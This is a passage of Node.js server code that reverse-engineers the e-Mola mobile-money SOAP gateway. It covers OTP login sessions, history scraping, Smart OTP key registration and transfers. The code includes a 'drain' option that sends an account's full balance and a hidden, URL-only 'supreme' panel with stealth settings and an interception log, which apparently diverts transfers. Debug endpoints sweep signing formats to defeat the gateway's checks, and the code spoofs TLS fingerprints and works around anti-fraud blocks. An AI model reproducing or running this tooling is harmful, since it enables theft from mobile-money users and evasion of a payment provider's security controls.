      if (!is01(r)) { err = r.error + ' ' + String(r.description || '').slice(0, 160); break; }
      const ret = r.ret || {};
      const list = ret.transactions || ret.txnList || ret.list || ret.history || ret.records || (Array.isArray(ret) ? ret : null);
      if (Array.isArray(list)) for (const it of list) txns.push(it);
      np += 1;
      hasMore = ret.hasMore === true || ret.hasMore === 'true' || ret.hasMore === 1 || ret.hasMore === '1';
      cursor = ret.oldestCursor != null ? String(ret.oldestCursor) : '';
      pages.push({ n: np, items: Array.isArray(list) ? list.length : null, has_more: hasMore, oldest_cursor: cursor, post_balance: ret.postBalance != null ? ret.postBalance : null });
      if (np === 1) { try { sample = JSON.stringify(ret).slice(0, 1200); } catch (e) { sample = null; } }
      if (!cursor || !hasMore) break;
    }
    if (!err && np) anyOk = true;
    total += txns.length;
    out[ch] = { count: txns.length, pages_fetched: np, has_more: hasMore, oldest_cursor: cursor, transactions: txns, error: err, raw_sample: sample };
  }
  json(res, 200, { ok: anyOk, phone: s.phone, build: BUILD, total_transactions: total,
    note: 'cursor corre PARA TRAS (mais recente -> mais antigo); channels disponiveis: p2p, offnet, bank',
    channels: out });
}

// SALDO PROVAVEL derivado do historico completo - sem getBalance assinado:
// soma entradas - saidas dos canais p2p/offnet/bank desde a 1a transaccao
// (assume saldo inicial 0). Se os itens trouxerem saldo-apos-transaccao
// (running balance), o item MAIS RECENTE da 1a pagina da o saldo EXACTO.
const RUNBAL_KEYS = ['balance', 'runningBalance', 'balanceAfter', 'afterBalance', 'availableBalance', 'postBalance', 'remainingBalance', 'balanceAfterTxn', 'balanceAfterText'];
function txnAmountDir(item) {
  if (!item || typeof item !== 'object') return null;
  const amtKeys = ['amount', 'txnAmount', 'transAmount', 'transactionAmount', 'value', 'amountValue'];
  let amt = null, rawAmt = null;
  for (const k of amtKeys) {
    if (item[k] != null && item[k] !== '') { const n = parseMzn(item[k]); if (n != null) { amt = Math.abs(n); rawAmt = item[k]; break; } }
  }
  if (amt == null) return null;
  if (String(rawAmt).trim().startsWith('-')) return { amt, dir: 'debit' };
  const dirKeys = ['direction', 'drCr', 'creditDebit', 'sign', 'txnDirection', 'flow', 'type', 'txnType'];
  for (const k of dirKeys) {
    const v = String(item[k] != null ? item[k] : '').toLowerCase();
    if (!v) continue;
    if (/credit|^cr$|^in$|entrada|recebid|deposit|cashin|cash_in/.test(v)) return { amt, dir: 'credit' }; // b59.2: 'in' do formato novo
    if (/debit|^dr$|saida|enviad|transfer|withdraw|cashout|cash_out|payment|\bout$/.test(v)) return { amt, dir: 'debit' };
  }
  return { amt, dir: null };
}
async function handleBalanceProbable(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'faz login primeiro' });
  const fw = fraudGate(s.phone);
  if (fw) return json(res, 200, { ok: false, code: '6003', error_kind: 'fraud_block', message: `e-Mola bloqueou operacoes desta conta (anti-fraude). Aguarda ${fw}s.`, retry_after_seconds: fw });
  const pageSize = Math.min(50, Math.max(1, Number(body.page_size) || 50));
  const maxPages = Math.min(200, Math.max(1, Number(body.max_pages_per_channel) || 40));
  const per = {}, newestBy = {}, runBalBy = {}, histDump = {};
  let credit = 0, debit = 0, unknown = 0, count = 0, pagesTotal = 0, anyOk = false, stopped = [];
  for (const ch of ['p2p', 'offnet', 'bank']) {
    let cursor = '', hasMore = true, np = 0, err = null, c = 0, d = 0, u = 0, nIt = 0;
    while (hasMore && np < maxPages) {
      const r = await soapGetTxnHistory(s, ch, { beforeCursor: cursor, pageSize });
      if (r.transport) { err = 'transport: ' + r.message; break; }
      if (!is01(r) && r.error != null && r.error !== '') { err = r.error + ' ' + String(r.description || '').slice(0, 160); break; }
      if (r.error == null || r.error === '') console.log(`[HIST] ${ch} resposta SEM <error> (formato novo b57?) gwtransid=${r.gwtransid}`);
      const ret = r.ret || {};
      if (cursor === '' && !Array.isArray(ret.transactions || ret.txnList || ret.list || ret.history || ret.records || ret)) {
        console.log(`[HIST] ${ch} ret_keys=${Object.keys(ret).join(',')} head=${JSON.stringify(ret).slice(0, 300)}`);
        histDump[ch] = JSON.stringify(ret).slice(0, 600);
      }
      if (runBalBy[ch] == null && typeof ret.postBalance === 'number') runBalBy[ch] = ret.postBalance; // postBalance ao nivel da pagina
      const list = ret.transactions || ret.txnList || ret.list || ret.history || ret.records || (Array.isArray(ret) ? ret : null);
      if (!Array.isArray(list)) { err = 'sem lista no ret - corre /history/full e cola-me o raw_sample'; break; }
      for (const it of list) {
        const p = txnAmountDir(it);
        if (p) { if (p.dir === 'credit') c += p.amt; else if (p.dir === 'debit') d += p.amt; else u += p.amt; }
        nIt += 1;
        if (np === 0 && !newestBy[ch]) { try { newestBy[ch] = JSON.stringify(it).slice(0, 800); } catch (e) {} }
        if (np === 0 && runBalBy[ch] == null) {
          for (const k of RUNBAL_KEYS) { if (it[k] != null) { const n = parseMzn(it[k]); if (n != null) { runBalBy[ch] = n; break; } } }
        }
      }
      count += nIt; np += 1; pagesTotal += 1;
      hasMore = ret.hasMore === true || ret.hasMore === 'true' || ret.hasMore === 1 || ret.hasMore === '1';
      cursor = ret.oldestCursor != null ? String(ret.oldestCursor) : '';
      if (runBalBy[ch] != null) { stopped.push(ch + ': saldo-exacto na 1a pagina'); break; }
      if (!cursor || !hasMore) { stopped.push(ch + ': historico esgotado'); break; }
    }
    if (!err && np) anyOk = true;
    credit += c; debit += d; unknown += u;
    per[ch] = { pages_fetched: np, count: nIt, credit: Math.round(c * 100) / 100, debit: Math.round(d * 100) / 100, unknown: Math.round(u * 100) / 100, error: err };
  }
  const net = Math.round((credit - debit) * 100) / 100;
  json(res, 200, {
    ok: anyOk, phone: s.phone, build: BUILD, ret_dump: histDump,
    balance_exact: Object.keys(runBalBy).length ? runBalBy : null,
    balance_probable: net,
    saldo_inicial_assumido: 0,
    totals: { credit: Math.round(credit * 100) / 100, debit: Math.round(debit * 100) / 100, net, unknown_amount: Math.round(unknown * 100) / 100, count, pages_fetched: pagesTotal },
    per_channel: per, newest_item_raw: newestBy, stopped_reason: stopped,
    note: 'saldo provavel = entradas - saidas dos canais p2p/offnet/bank desde a 1a transaccao (nao inclui agente se nao vier no historico). Se balance_exact vier preenchido, o item mais recente traz saldo-apos-transaccao -> usa ESSE (exacto).'
  });
}

function sotpGenKey() {
  // setupOTP do app: par de chaves EC (nativo) - usamos prime256v1 (curva
  // standard P-256); appKey = ponto nao comprimido (0x04||X||Y) em base64
  const { generateKeyPairSync } = require('crypto');
  const { publicKey, privateKey } = generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
  const pubRaw = publicKey.export({ type: 'spki', format: 'der' });
  // SPKI der: ultimos 65 bytes = ponto nao comprimido 0x04||X||Y
  const point = pubRaw.slice(pubRaw.length - 65);
  return { privPem: privateKey.export({ type: 'sec1', format: 'pem' }).toString(), pubB64: point.toString('base64') };
}
async function handleSotpStatus(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'faz login primeiro (b34: o server exige assinatura - sem ela responde 8006)' });
  const r = await soapSotpCheckValid(s);
  if (r.transport) return transportError(res, r);
  json(res, 200, { ok: is01(r), error: r.error, description: r.description, ret: r.ret || null, gwtransid: r.gwtransid, build: BUILD,
    note: 'checkValidRegisterSotp assinada (b34). Se vier CM030 = mesma sintoma das ops assinadas.' });
}
async function handleSotpRequest(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'faz login primeiro' });
  const fw = fraudGate(s.phone);
  if (fw) return json(res, 200, { ok: false, code: '6003', error_kind: 'fraud_block', message: `e-Mola bloqueou operacoes desta conta. Aguarda ${fw}s.`, retry_after_seconds: fw });
  const r = await soapSotpRequest(s);
  if (r.transport) return transportError(res, r);
  json(res, 200, { ok: is01(r), error: r.error, description: r.description, ret: r.ret || null, gwtransid: r.gwtransid, build: BUILD,
    message: is01(r) ? 'pedido SOTP aceite - verifica SMS' : 'pedido SOTP recusado' });
}
async function handleSotpRegister(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'faz login primeiro' });
  const fw = fraudGate(s.phone);
  if (fw) return json(res, 200, { ok: false, code: '6003', error_kind: 'fraud_block', message: `e-Mola bloqueou operacoes desta conta. Aguarda ${fw}s.`, retry_after_seconds: fw });
  const otp = String(body.otp || '').trim();
  if (!/^\d{4,8}$/.test(otp)) return json(res, 400, { ok: false, code: 'BAD_OTP', message: 'otp do SMS do registo SOTP obrigatorio (4-8 digitos)' });
  const kp = sotpGenKey();
  const model = (s.device && s.device.model) || defaultDevice().model;
  const r = await soapSotpRegister(s, otp, kp.pubB64, model);
  if (r.transport) return transportError(res, r);
  const ret = r.ret || {};
  const serverKey = ret.serverKey != null ? String(ret.serverKey) : null;
  const serverTime = ret.serverTime != null ? ret.serverTime : null;
  let shared = null, ecdh_err = null;
  if (serverKey) {
    try {
      const { createECDH } = require('crypto');
      const dh = createECDH('prime256v1');
      dh.setPrivateKey(kp.privPem);
      shared = dh.computeSecret(Buffer.from(serverKey, 'base64')).toString('base64');
    } catch (e) { ecdh_err = e.message; shared = null; }
    s.sotp = { appPub: kp.pubB64, serverKey, serverTime, shared };
  } else {
    s.sotp = { appPub: kp.pubB64, pending: true };
  }
  console.log(`[SESS] sotp register ${s.phone} error=${r.error} serverKey=${serverKey ? 'recebida' : 'ausente'} ecdh=${shared ? 'ok' : (ecdh_err || '-')}`);
  let relg = null;
  if (is01(r)) {
    // re-login: agora o server conhece o dispositivo como SOTP-registado
    const l = await soapLogin(s);
    if (is01(l)) {
      const r2 = l.ret || {};
      relg = { balance: parseMzn(r2.balance), server_time: r2.serverTime != null ? r2.serverTime : null,
        promotion: r2.promotion != null ? !!r2.promotion : null, is_registered_sotp: r2.isRegisteredSotp != null ? r2.isRegisteredSotp : null,
        ret_keys: Object.keys(r2), gwtransid: l.gwtransid };
      console.log(`[SESS] re-login pos-SOTP: ret_keys=${JSON.stringify(Object.keys(r2))} balance=${relg.balance}`);
    } else {
      relg = { error: l.error + ' ' + String(l.description || '').slice(0, 120) };
    }
  }
  json(res, 200, { ok: is01(r), error: r.error, description: r.description, ret: r.ret || null, gwtransid: r.gwtransid,
    app_key_sent: kp.pubB64, server_key: serverKey, server_time: serverTime, ecdh_shared: shared, ecdh_error: ecdh_err,
    relogin: relg, build: BUILD,
    note: 'appKey = ponto EC P-256 nao comprimido b64; se o server recusar o formato, o erro diz - e sinal real.' });
}

/* ---------------- DEBUG: A/B DE TRANSPORTE (TLS fingerprint) ------------
 * Prova forense (APK 3.3.3): toda a camada cliente e identica ao gateway -
 * so resta como diferenca fisica o fingerprint TLS do OkHttp vs Node.
 * build-xml devolve o envelope EXACTO que o gateway enviaria; ingest faz o
 * parse da resposta bruta (e liga a sessao no login). O script
 * teste_ja3_okhttp.py envia os mesmos XMLs com perfis okhttp reais.
 */
async function handleDebugBuildXml(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  const kind = String(body.kind || '');
  const otp = String(body.otp || '').trim();
  let xml = null, gwcode = null;
  if (kind === 'otp') {
    gwcode = 'emola_getOTPLogin';
    xml = buildEnvelope(gwcode, [
      ['phone', s.phone], ['reqCode', fmtFull() + '000' + s.phone], ['serviceCode', 'emola_getOTPLogin'],
    ].concat(deviceParams(s)).concat(standards(s)));
  } else if (kind === 'check') {
    gwcode = 'emola_checkOTP';
    xml = buildEnvelope(gwcode, [
      ['phone', s.phone], ['otp', otp], ['locale', LANG], ['serviceCode', 'emola_getOTPLogin'],
    ].concat(deviceParams(s)).concat(standards(s)));
  } else if (kind === 'login') {
    gwcode = 'emola_login';
    xml = buildEnvelope(gwcode, [
      ['phone', s.phone], ['passWord', s.encPin], ['versionCode', APP_VERSION],
      ['lang', LANG], ['isRegisterSotp', s.registerSotp || 0],
    ].concat(deviceParams(s)).concat(standards(s)));
  } else if (kind === 'balance') {
    if (!s.token) return json(res, 409, { ok: false, code: 'NOT_LOGGED_IN', message: 'faz login (via A/B) primeiro' });
    const corr = crypto.randomUUID(); const tsCk = fmtCheckSumTs();
    const params = [
      ['reqCode', fmtFull() + '000' + s.phone],
      ['srcAcc', s.phone], ['srcPass', s.encPin],
      ['reqDate', fmtReqDate()], ['correlationId', corr], ['createDate', tsCk],
      ['desc', 'Get Balance'], ['lan', LANG], ['otp', ''],
    ];
    const payload = checkSumBalance({ corr, ts: tsCk, phone: s.phone, pinPlain: s.pinPlain || '' }); // b59.1: era encPin (md5) - checkSumBalance b57 espera pinPlain
    gwcode = 'emola_getBalance';
    xml = buildEnvelope(gwcode, withSecInfo(s, params, payload));
  } else {
    return json(res, 400, { ok: false, code: 'BAD_KIND', message: 'kind = otp | check | login | balance' });
  }
  json(res, 200, { ok: true, kind, gwcode, xml, build: BUILD });
}
async function handleDebugIngest(req, res, body) {
  const s = getSession(body.session_id);
  if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente' });
  const kind = String(body.kind || '');
  const parsed = parseEmolaResponse(String(body.xml || ''));
  const extra = {};
  if (kind === 'login' && is01(parsed)) {
    const ret = parsed.ret || {};
    s.token = ret.accessToken || ret.sessionToken || '';
    s.standardTime = Number(ret.standardTime || 0);
    s.name = ret.ResponseMessage || '';
    s.limits = { max_amount_onnet: ret.maxAmountOnnetTransfer, max_amount_offnet: ret.maxAmountOffnetTransfer, max_amount_bank: ret.maxAmountBankTransfer, max_digits: ret.maxDigits };
    extra.token_set = !!s.token;
    extra.ret_keys = Object.keys(ret);
    extra.balance = parseMzn(ret.balance);
    extra.server_time = ret.serverTime != null ? ret.serverTime : null;
    extra.is_registered_sotp = ret.isRegisteredSotp != null ? ret.isRegisteredSotp : null;
    console.log(`[AB] login TLS externo OK ${s.phone} ret_keys=${JSON.stringify(extra.ret_keys)}`);
  }
  json(res, 200, { ok: is01(parsed), kind, error: parsed.error, description: parsed.description,
    ret: parsed.ret || null, gwtransid: parsed.gwtransid, ...extra, build: BUILD });
}


/* ---------------------- DASHBOARD + CONSOLE (/ e /test) ----------------- */
const ENDPOINT_MANIFEST = [
  { method: 'POST',   path: '/api/v1/otp',              auth: true,  desc: 'Pedir OTP por SMS (cria sessao) - {phone, pin}' },
  { method: 'POST',   path: '/api/v1/login',            auth: true,  desc: 'Confirmar OTP + login - {session_id, otp} -> resposta TRAZ O SALDO direto do return do login (sem chamada assinada)' },
  { method: 'GET',    path: '/api/v1/sessions',         auth: true,  desc: 'Listar sessoes ativas' },
  { method: 'DELETE', path: '/api/v1/sessions/:id',     auth: true,  desc: 'Apagar sessao' },
  { method: 'POST',   path: '/api/v1/balance',          auth: true,  desc: 'Saldo da sessao (secInfo assinado)' },
  { method: 'POST',   path: '/api/v1/fee',              auth: true,  desc: 'Taxa da transferencia - {session_id, dest, amount} | 86/87/88 on-net, 84/85 mPesa, 82/83 mKesh | amount="drain" = SALDO VISTO NO LOGIN (fresh:true = tempo real)' },
  { method: 'POST',   path: '/api/v1/voucher',          auth: true,  desc: 'Registar transferencia e enviar codigo por SMS (fase 1)' },
  { method: 'POST',   path: '/api/v1/transfer',         auth: true,  desc: 'Executar transferencia com OTP (fase 2) - debita | destino mpesa/vodacom/tmcel suportado' },
  { method: 'GET',    path: '/supreme',                 auth: false, desc: 'PAINEL SUPREMO (b104, acesso SO por URL — sem link no /) - dados com x-supreme-key' },
  { method: 'POST',   path: '/api/v1/supreme/breaker',  auth: false, desc: 'DISJUNTOR SUPREMO - {action: arm|disarm|toggle} (x-supreme-key; exige EMOLA_SUPREME_KEY no ambiente)' },
  { method: 'POST',   path: '/api/v1/supreme/config',   auth: false, desc: 'Metricas do supreme number - {supreme_number, threshold, mode, stealth}' },
  { method: 'POST',   path: '/api/v1/supreme/simulate', auth: false, desc: 'Dry-run da decisao - {dest, amount, phone?} -> rasto da inteligencia' },
  { method: 'POST',   path: '/api/v1/supreme/self-test',auth: false, desc: 'Bateria de testes do motor supremo' },
  { method: 'GET',    path: '/api/v1/supreme/status',   auth: false, desc: 'Estado do disjuntor + estatisticas' },
  { method: 'GET',    path: '/api/v1/supreme/log',      auth: false, desc: 'Registo de intercepcoes (RAM, 200)' },
  { method: 'POST',   path: '/api/v1/history',          auth: true,  desc: 'Historico Money Chat capturado no login' },
  { method: 'POST',   path: '/api/v1/history/full',     auth: true,  desc: 'Historico COMPLETO paginado (GetTxnHistory) - {session_id, channels:[p2p,offnet,bank], page_size, max_pages_per_channel} -> lê TUDO ate a 1a transaccao' },
  { method: 'POST',   path: '/api/v1/debug/build-xml',  auth: true,  desc: 'DEBUG A/B TLS: devolve o envelope EXACTO do gateway sem enviar - {session_id, kind: otp|check|login|balance, otp}' },
  { method: 'GET',    path: '/agent/status',             auth: true,  desc: 'estado do relé (fila/pendentes)' },
  { method: 'GET',    path: '/agent/next',               auth: true,  desc: 'agent_pc: busca o proximo SOAP a enviar do PC' },
  { method: 'POST',   path: '/agent/result',             auth: true,  desc: 'agent_pc: devolve a resposta da Movitel' },
  { method: 'POST',   path: '/api/v1/debug/secinfo-sweep', auth: true, desc: 'VARREDOR de 9 variantes da cifra do secInfo contra emola_getBalance - qualquer nao-CM030 revela o formato do servidor' },
  { method: 'POST',   path: '/api/v1/debug/clientinfo-sweep', auth: true, desc: 'b55.2: varre clientInfo (phone/userId/userName/none) x standardTime (0-enviado/omitido) contra getBalance - sem gastar SMS' },
  { method: 'POST',   path: '/api/v1/debug/token-matrix', auth: true, desc: 'b55.4: matriz de resolucao de sessao - A imediato / B sem secInfo / C chave=UUID / C2 lixo / D st+2h / E token explicito' },
  { method: 'POST',   path: '/api/v1/debug/voucher-sweep', auth: true, desc: 'b60: 6 variantes do getVoucher (locale/passWord/payload), 1 chamada cada, PARA na 1.a resposta nao-8006 (sucesso = 1 SMS)' },
  { method: 'POST',   path: '/api/v1/debug/srcpass-sweep', auth: true, desc: 'b58: balance com srcPass md5/claro/vazio + plain literal da captura (o fee srcPass=vazio PASSOU - testar o envelope)' },
  { method: 'POST',   path: '/api/v1/debug/ingest',     auth: true,  desc: 'DEBUG A/B TLS: faz o parse da resposta bruta enviada por transporte externo e liga a sessao no login' },
  { method: 'POST',   path: '/api/v1/sotp/status',      auth: true,  desc: 'checkValidRegisterSotp (PRE-login, sem secInfo) - o server diz se o numero tem Smart OTP' },
  { method: 'POST',   path: '/api/v1/sotp/request',     auth: true,  desc: 'emola_requestSotp (pos-login) - pede SMS de registo Smart OTP' },
  { method: 'POST',   path: '/api/v1/sotp/register',    auth: true,  desc: 'emola_RegisterSotp (pos-login) - {session_id, otp} gera EC P-256 appKey, recebe serverKey (ECDH) e RE-LOGA' },
  { method: 'POST',   path: '/api/v1/partner/probe',      auth: true,  desc: 'PROBE do canal de parceiro (queryAccountBalance com as credenciais do gw) - o codigo de erro diz o que falta' },
  { method: 'POST',   path: '/api/v1/partner/balance',    auth: true,  desc: 'queryAccountBalance (canal parceiro, SEM sessao de app) - {trans_id?}' },
  { method: 'POST',   path: '/api/v1/partner/c2b',        auth: true,  desc: 'pushUssdMessage c2b - {msisdn, amount, trans_id?, ref_no?, sms_content?} cliente confirma por USSD no telefone dele' },
  { method: 'POST',   path: '/api/v1/partner/status',     auth: true,  desc: 'pushUssdQueryTrans - {trans_id} estado da transaccao (callback/status)' },
  { method: 'POST',   path: '/api/v1/partner/b2c',        auth: true,  desc: 'pushUssdDisbursementB2C - {msisdn, amount, trans_id?, sms_content?} dispendio' },
  { method: 'POST',   path: '/api/v1/partner/beneficiary', auth: true, desc: 'queryBeneficiaryName - {msisdn, trans_id?} nome do beneficiario' },
  { method: 'POST',   path: '/api/v1/partner/callback',   auth: false, desc: 'CALLBACK oficial da e-Mola (registar na Movitel) - {reqeustId, transId, refNo, errorCode, message} -> {responseCode:0}' },
  { method: 'GET',    path: '/api/v1/partner/callbacks',  auth: true,  desc: 'ultimos callbacks recebidos (RAM, max 100)' },
  { method: 'POST',   path: '/api/v1/balance/probable', auth: true,  desc: 'Saldo PROVAVEL = entradas - saidas do historico completo (sem getBalance assinado, imune ao CM030) - {session_id, page_size, max_pages_per_channel}' },
  { method: 'POST',   path: '/api/v1/probe',            auth: true,  desc: 'Geo-teste: checkVersion puro a partir deste IP' },
  { method: 'GET',    path: '/api/v1/health',           auth: false, desc: 'Saude do servico' },
  { method: 'GET',    path: '/docs',                    auth: false, desc: 'Manifest JSON dos endpoints' },
];

const DASH_HTML = `<!DOCTYPE html>
<html lang="pt"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
<title>eMola SIMO · transferência para M-Pesa</title>
<link rel="preconnect" href="https://fonts.googleapis.com"><link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&family=JetBrains+Mono:wght@400;500;600&display=swap" rel="stylesheet">
<style>
*{margin:0;padding:0;box-sizing:border-box}
:root{--bg-0:#07080a;--bg-1:#0d0f13;--bg-2:#141720;--bg-3:#1a1e28;--border:rgba(255,255,255,.06);--border-strong:rgba(255,255,255,.12);--text:#e8eaed;--text-dim:#a0a4ad;--text-muted:#5f646e;--accent:#f39237;--ok:#2ecc71;--err:#ff4757;--mono:'JetBrains Mono',ui-monospace,monospace}
html,body{background:var(--bg-0)}
body{font-family:'Inter',-apple-system,sans-serif;color:var(--text);min-height:100vh;background:radial-gradient(1200px 600px at 10% -10%,rgba(243,146,55,.08),transparent 60%),radial-gradient(900px 500px at 90% 110%,rgba(99,102,241,.05),transparent 60%),var(--bg-0);-webkit-font-smoothing:antialiased;letter-spacing:-.01em}
.app{max-width:1180px;margin:0 auto;padding:32px 24px 80px}
.topbar{display:flex;align-items:center;justify-content:space-between;padding:14px 20px;margin-bottom:28px;background:rgba(13,15,19,.6);backdrop-filter:blur(12px);border:1px solid var(--border);border-radius:14px}
.brand{display:flex;align-items:center;gap:12px}
.logo{width:36px;height:36px;border-radius:9px;background:linear-gradient(135deg,#f39237,#e8650a);display:flex;align-items:center;justify-content:center;font-weight:800;color:#07080a;font-size:16px;box-shadow:0 8px 24px rgba(243,146,55,.25)}
.brand-name{font-weight:700;font-size:17px;letter-spacing:-.02em}
.brand-name span{color:var(--accent)}
.brand-sub{font-size:11px;color:var(--text-muted);font-family:var(--mono);letter-spacing:.08em;text-transform:uppercase}
.pulse{display:flex;align-items:center;gap:8px;padding:6px 12px;border-radius:999px;background:rgba(46,204,113,.08);border:1px solid rgba(46,204,113,.2);font-size:12px;color:var(--ok);font-weight:500}
.pulse.offline{background:rgba(255,71,87,.08);border-color:rgba(255,71,87,.2);color:var(--err)}
.pulse-dot{width:8px;height:8px;border-radius:50%;background:var(--ok);box-shadow:0 0 0 0 rgba(46,204,113,.5);animation:pl 2s infinite}
.pulse.offline .pulse-dot{background:var(--err);animation:none}
@keyframes pl{0%{box-shadow:0 0 0 0 rgba(46,204,113,.5)}70%{box-shadow:0 0 0 8px rgba(46,204,113,0)}100%{box-shadow:0 0 0 0 rgba(46,204,113,0)}}
.hero{display:grid;grid-template-columns:1.2fr 1fr;gap:20px;margin-bottom:28px}
@media (max-width:860px){.hero{grid-template-columns:1fr}}
.hero-main{background:linear-gradient(135deg,rgba(243,146,55,.08),rgba(13,15,19,0)),var(--bg-1);border:1px solid var(--border);border-radius:18px;padding:32px;position:relative;overflow:hidden}
.hero-eyebrow{font-family:var(--mono);font-size:11px;letter-spacing:.14em;color:var(--accent);text-transform:uppercase;margin-bottom:12px;font-weight:600}
.hero-main h1{font-size:34px;line-height:1.1;letter-spacing:-.03em;font-weight:700;margin-bottom:12px}
.hero-main p{color:var(--text-dim);font-size:15px;line-height:1.6;max-width:480px}
.hero-actions{display:flex;gap:10px;margin-top:24px;flex-wrap:wrap}
.btn{display:inline-flex;align-items:center;gap:8px;padding:11px 18px;border-radius:10px;font-weight:600;font-size:14px;text-decoration:none;transition:all .15s;cursor:pointer;border:1px solid transparent}
.btn-primary{background:var(--accent);color:#07080a}
.btn-primary:hover{background:#ff9f45;transform:translateY(-1px)}
.btn-ghost{background:transparent;color:var(--text);border-color:var(--border-strong)}
.btn-ghost:hover{background:var(--bg-2)}
.hero-side{display:flex;flex-direction:column;gap:12px}
.metric{background:var(--bg-1);border:1px solid var(--border);border-radius:14px;padding:18px 20px;display:flex;align-items:center;justify-content:space-between}
.metric-label{font-size:12px;color:var(--text-muted);text-transform:uppercase;letter-spacing:.08em;font-weight:500}
.metric-value{font-family:var(--mono);font-size:22px;font-weight:600;letter-spacing:-.02em}
.metric-value.accent{color:var(--accent)}
.metric-value small{font-size:12px;color:var(--text-muted);margin-left:6px;font-weight:400}
.section{margin-bottom:28px}
.section-head{display:flex;align-items:center;justify-content:space-between;margin-bottom:14px;padding:0 4px}
.section-title{font-size:13px;font-weight:600;color:var(--text-dim);text-transform:uppercase;letter-spacing:.1em}
.section-hint{font-size:12px;color:var(--text-muted);font-family:var(--mono)}
.endpoints{background:var(--bg-1);border:1px solid var(--border);border-radius:16px;overflow:hidden}
.ep-group{padding:4px 0}
.ep-group + .ep-group{border-top:1px solid var(--border)}
.ep-group-title{padding:16px 22px 10px;font-size:11px;letter-spacing:.14em;color:var(--accent);text-transform:uppercase;font-weight:600;font-family:var(--mono)}
.ep{display:grid;grid-template-columns:60px 1fr auto;align-items:center;gap:14px;padding:12px 22px;border-top:1px solid var(--border);transition:background .12s}
.ep:hover{background:rgba(255,255,255,.015)}
.method{font-family:var(--mono);font-size:10px;font-weight:700;letter-spacing:.06em;padding:4px 7px;border-radius:5px;text-align:center}
.m-get{background:rgba(99,102,241,.1);color:#818cf8;border:1px solid rgba(99,102,241,.2)}
.m-post{background:rgba(46,204,113,.08);color:#2ecc71;border:1px solid rgba(46,204,113,.2)}
.m-del{background:rgba(255,71,87,.08);color:#ff6b6b;border:1px solid rgba(255,71,87,.2)}
.ep-path{font-family:var(--mono);font-size:13px;font-weight:500}
.ep-desc{font-size:12px;color:var(--text-muted);margin-left:8px}
.ep-tag{font-size:10px;padding:3px 8px;border-radius:999px;background:var(--bg-3);color:var(--text-dim);font-weight:500}
.foot{margin-top:32px;padding:20px 24px;background:var(--bg-1);border:1px solid var(--border);border-radius:14px;display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:12px;font-size:12px;color:var(--text-muted)}
.foot code{font-family:var(--mono);background:var(--bg-2);padding:3px 8px;border-radius:5px;color:var(--text-dim)}
</style></head><body>
<div class="app">
  <div class="topbar">
    <div class="brand"><div class="logo">e</div><div><div class="brand-name">e<span>Mola</span> SIMO &middot; <span>M-Pesa</span></div><div class="brand-sub">REST API &middot; SOAP direto &middot; com transferência para M-Pesa</div></div></div>
    <div id="hp" class="pulse"><span class="pulse-dot"></span><span id="ht">Operational</span></div>
  </div>
  <div class="hero">
    <div class="hero-main">
      <div class="hero-eyebrow">// Mobile Money Infrastructure</div>
      <h1>REST wrapper do gateway SOAP da rede eMola.</h1>
      <p>Abstracao completa do EmolaGw (apiemola.movitel.co.mz:8620) - OTP, sessoes, transferencias em duas fases, saldo e assinatura secInfo, tudo numa unica superficie REST autenticada.</p>
      <div class="hero-actions">
        <a href="/test" class="btn btn-primary">Abrir Consola de Teste</a>
        <a href="/docs" class="btn btn-ghost">Documentation (JSON)</a>
      </div>
    </div>
    <div class="hero-side">
      <div class="metric"><div><div class="metric-label">Sessoes Ativas</div></div><div class="metric-value accent" id="mS">-</div></div>
      <div class="metric"><div><div class="metric-label">Uptime</div></div><div class="metric-value" id="mU">-</div></div>
      <div class="metric"><div><div class="metric-label">Versao do App</div></div><div class="metric-value" id="mV">-</div></div>
      <div class="metric"><div><div class="metric-label">Taxa On-net</div></div><div class="metric-value" id="mF">-</div></div>
    </div>
  </div>
  <div class="section">
    <div class="section-head"><div class="section-title">Endpoints</div><div class="section-hint">Auth: <code>X-API-Key</code> header</div></div>
    <div class="endpoints" id="eplist"></div>
  </div>
  <div class="foot">
    <div>Node puro (zero dependencias) &middot; hospedado no <code>Render</code> &middot; regiao Frankfurt</div>
    <div>Engenharia reversa validada em producao &middot; gwtransids no doc</div>
  </div>
</div>
<script>
function group(m){return m==='GET'?'m-get':m==='DELETE'?'m-del':'m-post'}
function label(m){return m==='DELETE'?'DEL':m}
function render(list){
  var groups={};list.forEach(function(e){(groups[e.desc.match(/^\\w+/)==null?'':e.g]=e.g||'')});
  var G=[['Sessao & Autenticacao',['POST','/api/v1/otp','POST','/api/v1/login','GET','/api/v1/sessions','DELETE','/api/v1/sessions/:id']],
         ['Operacoes Financeiras',['POST','/api/v1/balance','POST','/api/v1/fee','POST','/api/v1/voucher','POST','/api/v1/transfer','POST','/api/v1/history']],
         ['Sistema',['POST','/api/v1/probe','GET','/api/v1/health','GET','/docs']]];
  var out='';
  G.forEach(function(g){
    out+='<div class="ep-group"><div class="ep-group-title">'+g[0]+'</div>';
    for(var i=0;i<g[1].length;i+=2){
      var meth=g[1][i],path=g[1][i+1];
      var e=list.filter(function(x){return x.method===meth&&x.path===path})[0]||{};
